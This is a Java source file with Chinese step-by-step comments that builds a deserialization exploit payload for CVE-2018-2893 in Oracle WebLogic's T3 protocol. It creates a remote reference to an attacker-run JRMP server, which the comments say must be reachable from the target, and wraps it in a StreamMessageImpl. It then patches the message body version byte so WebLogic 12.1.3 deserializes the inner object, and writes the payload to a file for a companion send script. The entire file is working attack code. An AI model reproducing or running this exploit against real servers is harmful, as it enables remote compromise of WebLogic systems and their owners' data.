import sun.rmi.server.UnicastRef;
import sun.rmi.transport.LiveRef;
import sun.rmi.transport.tcp.TCPEndpoint;
import weblogic.jms.common.PayloadFactoryImpl;
import weblogic.jms.common.PayloadStream;
import weblogic.jms.common.StreamMessageImpl;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataInputStream;
import java.io.DataOutputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.rmi.server.ObjID;
import java.rmi.server.RemoteObjectInvocationHandler;
import java.util.Random;

public class T3Cve20182893PayloadBuilder {
    public static void main(String[] args) throws Exception {
        // 输出文件，后面交给 send_t3.py 作为 T3 消息体发送。
        String output = args.length > 0 ? args[0] : "payload.ser";

        // 攻击者 JRMP 服务地址。这个地址必须能被 WebLogic 服务端访问到。
        String host = args.length > 1 ? args[1] : "127.0.0.1";
        int port = args.length > 2 ? Integer.parseInt(args[2]) : 1099;

        // 1. TCPEndpoint 用来保存 RMI/JRMP 服务端的地址和端口。
        TCPEndpoint endpoint = new TCPEndpoint(host, port);

        // 2. 创建一个远程对象编号 ObjID，并和 TCPEndpoint 一起放入 LiveRef（活跃的远程对象引用）。
        //    每次运行都会生成新的 ObjID，避免 WebLogic JVM 复用已经登记过的远程引用。
        LiveRef liveRef = new LiveRef(new ObjID(new Random().nextInt()), endpoint, false);

        // 3. 把 LiveRef 放进 UnicastRef（可以通过 JRMP 访问的远程引用）。
        UnicastRef unicastRef = new UnicastRef(liveRef);

        // 4. 通过 RemoteObjectInvocationHandler 用 unicastRef 创建一个 RMI 远程对象动态代理的调用处理器。
        RemoteObjectInvocationHandler handler = new RemoteObjectInvocationHandler(unicastRef);

        // 5. 不再创建动态代理，而是把 RemoteObjectInvocationHandler 序列化后放进 StreamMessageImpl。
        byte[] payloadBytes = wrapWithStreamMessage(serialize(handler));

        // 6. 把外层 StreamMessageImpl 的序列化数据写入文件，生成第一阶段 payload。
        try (FileOutputStream out = new FileOutputStream(output)) {
            out.write(payloadBytes);
        }
    }

    // 把内层对象封装进 StreamMessageImpl，生成最终要通过 T3 发送的外层数据。
    private static byte[] wrapWithStreamMessage(byte[] innerBytes) throws Exception {
        // 5.1 StreamMessageImpl 读取消息体时，先读数据长度，再读真正的内层对象数据。
        byte[] payloadBytes;
        try (ByteArrayOutputStream byteStream = new ByteArrayOutputStream();
            DataOutputStream dataStream = new DataOutputStream(byteStream)) {
                dataStream.writeInt(innerBytes.length);
                dataStream.write(innerBytes);
                payloadBytes = byteStream.toByteArray();
        }

        // 5.2 把内层远程引用数据放进 StreamMessageImpl 的 payload 字段。
        StreamMessageImpl wrapper = new StreamMessageImpl();
        PayloadStream payload = (PayloadStream) PayloadFactoryImpl.createPayload(
            new DataInputStream(new ByteArrayInputStream(payloadBytes))
        );
        wrapper.setPayload(payload);

        // 5.3 先正常序列化外层 StreamMessageImpl。
        byte[] outerBytes = serialize(wrapper);

        // 5.4 WebLogic 12.1.3 只有消息体版本为 1 时，才会反序列化内层对象。
        int bodyVersionOffset = findBodyVersionOffset(outerBytes, innerBytes.length);
        outerBytes[bodyVersionOffset] = 1;
        return outerBytes;
    }

    // 把对象序列化成 byte[]，供 StreamMessageImpl 或文件输出使用。
    private static byte[] serialize(Object object) throws IOException {
        try (ByteArrayOutputStream byteStream = new ByteArrayOutputStream();
             ObjectOutputStream objectStream = new ObjectOutputStream(byteStream)) {
            objectStream.writeObject(object);
            return byteStream.toByteArray();
        }
    }

    // 查找 StreamMessageImpl 消息体版本号的偏移量。
    private static int findBodyVersionOffset(byte[] outerBytes, int innerLength) throws IOException {
        byte[] marker = new byte[]{
            3,
            (byte) (innerLength >>> 24),
            (byte) (innerLength >>> 16),
            (byte) (innerLength >>> 8),
            (byte) innerLength,
            (byte) 0xac,
            (byte) 0xed,
            0,
            5
        };

        for (int i = 0; i <= outerBytes.length - marker.length; i++) {
            boolean matched = true;
            for (int j = 0; j < marker.length; j++) {
                if (outerBytes[i + j] != marker[j]) {
                    matched = false;
                    break;
                }
            }
            if (matched) {
                return i;
            }
        }

        throw new IOException("StreamMessageImpl body version marker not found");
    }
}
